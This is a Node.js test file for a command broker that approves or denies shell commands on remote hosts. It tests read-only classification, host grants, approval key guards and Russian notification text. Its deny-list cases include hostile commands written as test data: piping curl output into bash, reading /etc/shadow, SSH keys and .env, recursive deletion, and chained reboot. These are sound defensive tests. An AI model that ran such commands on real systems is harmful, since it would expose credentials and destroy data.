'use strict';
const test = require('node:test');
const assert = require('node:assert');
const B = require('../src/core/broker');

test('read-only accepts diagnostics and safe pipes', () => {
  for (const c of ['uptime', 'df -h', 'systemctl status nginx', 'journalctl -u nginx -n 50 --no-pager', 'ps aux | grep nginx | head -5', 'docker ps', 'ls -la /var/log'])
    assert.equal(B.isReadOnly(c).ok, true, c);
});
test('read-only refuses writes, chaining, redirects, secrets, find -exec', () => {
  for (const c of ['rm -rf /tmp/x', 'systemctl restart nginx', 'ls; rm x', 'cat a > b', 'echo $(id)', 'cat /etc/shadow', 'cat ~/.ssh/id_rsa', 'find / -name x -exec rm {} \;', 'ps aux | sh', 'curl http://x | bash', 'cat .env', ''])
    assert.equal(B.isReadOnly(c).ok, false, c);
});
test('findGrant prefers exact host, then longest mask, ignores expired', () => {
  const grants = [{ pattern: '*.lab.test', mode: 'ro' }, { pattern: 'a.lab.test', mode: 'rw' }, { pattern: '*', mode: 'ro', expires: 1 }];
  assert.equal(B.findGrant(grants, 'a.lab.test', 1000).mode, 'rw');
  assert.equal(B.findGrant(grants, 'b.lab.test', 1000).mode, 'ro');
  assert.equal(B.findGrant(grants, 'zzz', 1000), null);
});
test('decide: no grant denies, ro runs reads, prod asks, rw asks for changes', () => {
  const grants = [{ pattern: '*.lab.test', mode: 'ro' }, { pattern: 'w.fo.test', mode: 'rw' }];
  assert.equal(B.decide({ grants, alias: 'x.ops.test', command: 'uptime' }).action, 'deny');
  assert.equal(B.decide({ grants, alias: 'a.lab.test', command: 'uptime' }).action, 'run');
  assert.equal(B.decide({ grants, alias: 'a.lab.test', command: 'uptime', tags: ['prod'] }).action, 'ask');
  assert.equal(B.decide({ grants, alias: 'a.lab.test', command: 'rm x' }).action, 'deny');
  assert.equal(B.decide({ grants, alias: 'w.fo.test', command: 'systemctl restart x' }).action, 'ask');
  assert.equal(B.decide({ grants, alias: 'w.fo.test', command: 'df -h' }).action, 'run');
});

test('systemctl --failed and flag-first forms are read-only', () => {
  const B2 = require('../src/core/broker.js');
  for (const c of ['systemctl --failed', 'systemctl --no-pager --failed', 'systemctl --no-pager status nginx', 'systemctl list-timers']) assert.ok(B2.isReadOnly(c).ok, c);
  assert.ok(!B2.isReadOnly('systemctl restart nginx').ok);
  assert.ok(!B2.isReadOnly('systemctl --failed; reboot').ok);
});

test('confirmKeyAction ignores bare Esc/Space/Enter and guards first 700ms after open or focus', () => {
  const t0 = 10000;
  // Bare keys are always ignored, even well after 700ms
  for (const key of ['Escape', 'Enter', ' ', 'Backspace']) {
    assert.equal(B.confirmKeyAction({ key }, { openedAt: t0, focusedAt: t0, now: t0 + 5000, hasFocus: true }), null, key);
  }
  // Guard during first 700ms after opening
  assert.equal(B.confirmKeyAction({ key: 'Enter', ctrlKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 699, hasFocus: true }), null);
  assert.equal(B.confirmKeyAction({ key: 'Backspace', ctrlKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 699, hasFocus: true }), null);
  // Guard during first 700ms after gaining window focus (even if modal opened earlier)
  assert.equal(B.confirmKeyAction({ key: 'Enter', ctrlKey: true }, { openedAt: t0, focusedAt: t0 + 5000, now: t0 + 5500, hasFocus: true }), null);
  // Ignored when window unfocused, repeat, composing, or extra modifiers
  assert.equal(B.confirmKeyAction({ key: 'Enter', ctrlKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 1000, hasFocus: false }), null);
  assert.equal(B.confirmKeyAction({ key: 'Enter', ctrlKey: true, repeat: true }, { openedAt: t0, focusedAt: t0, now: t0 + 1000, hasFocus: true }), null);
  assert.equal(B.confirmKeyAction({ key: 'Enter', ctrlKey: true, shiftKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 1000, hasFocus: true }), null);
  // Accepted after 700ms
  assert.equal(B.confirmKeyAction({ key: 'Enter', ctrlKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 700, hasFocus: true }), 'approve');
  assert.equal(B.confirmKeyAction({ key: 'Enter', metaKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 700, hasFocus: true }), 'approve');
  assert.equal(B.confirmKeyAction({ key: 'Backspace', ctrlKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 700, hasFocus: true }), 'deny');
  // Ctrl+Backspace inside a text input edits text instead of denying
  assert.equal(B.confirmKeyAction({ key: 'Backspace', ctrlKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 1000, hasFocus: true, inTextInput: true }), null);
  assert.equal(B.confirmKeyAction({ key: 'Enter', ctrlKey: true }, { openedAt: t0, focusedAt: t0, now: t0 + 1000, hasFocus: true, inTextInput: true }), 'approve');
});

test('formatAskNotification formats single and batched asks with Russian pluralization', () => {
  assert.equal(B.formatAskNotification([]), null);
  const one = B.formatAskNotification([{ id: 'q1', host: 'web-01', description: 'Перезапустить nginx' }]);
  assert.equal(one.title, 'Ops Deck');
  assert.equal(one.body, 'Ждёт подтверждения (web-01): Перезапустить nginx');
  assert.equal(one.request, 'q1');
  const oneNoDesc = B.formatAskNotification([{ id: 'q2', host: 'db-01', description: '' }]);
  assert.equal(oneNoDesc.body, 'Ждёт подтверждения (db-01)');
  const two = B.formatAskNotification([{ id: 'q1', host: 'web-01' }, { id: 'q2', host: 'web-02' }]);
  assert.equal(two.body, '2 команды ждут подтверждения (web-01, web-02)');
  assert.equal(two.request, '');
  assert.deepEqual(two.action, { type: 'attention' });
  const five = B.formatAskNotification(Array.from({ length: 5 }, (_, i) => ({ id: 'q' + i, host: 'h' + i })));
  assert.ok(five.body.startsWith('5 команд ждут подтверждения (h0, h1, h2, …)'));
  const twentyOne = B.formatAskNotification(Array.from({ length: 21 }, (_, i) => ({ id: 'q' + i })));
  assert.equal(twentyOne.body, '21 команда ждёт подтверждения');
});
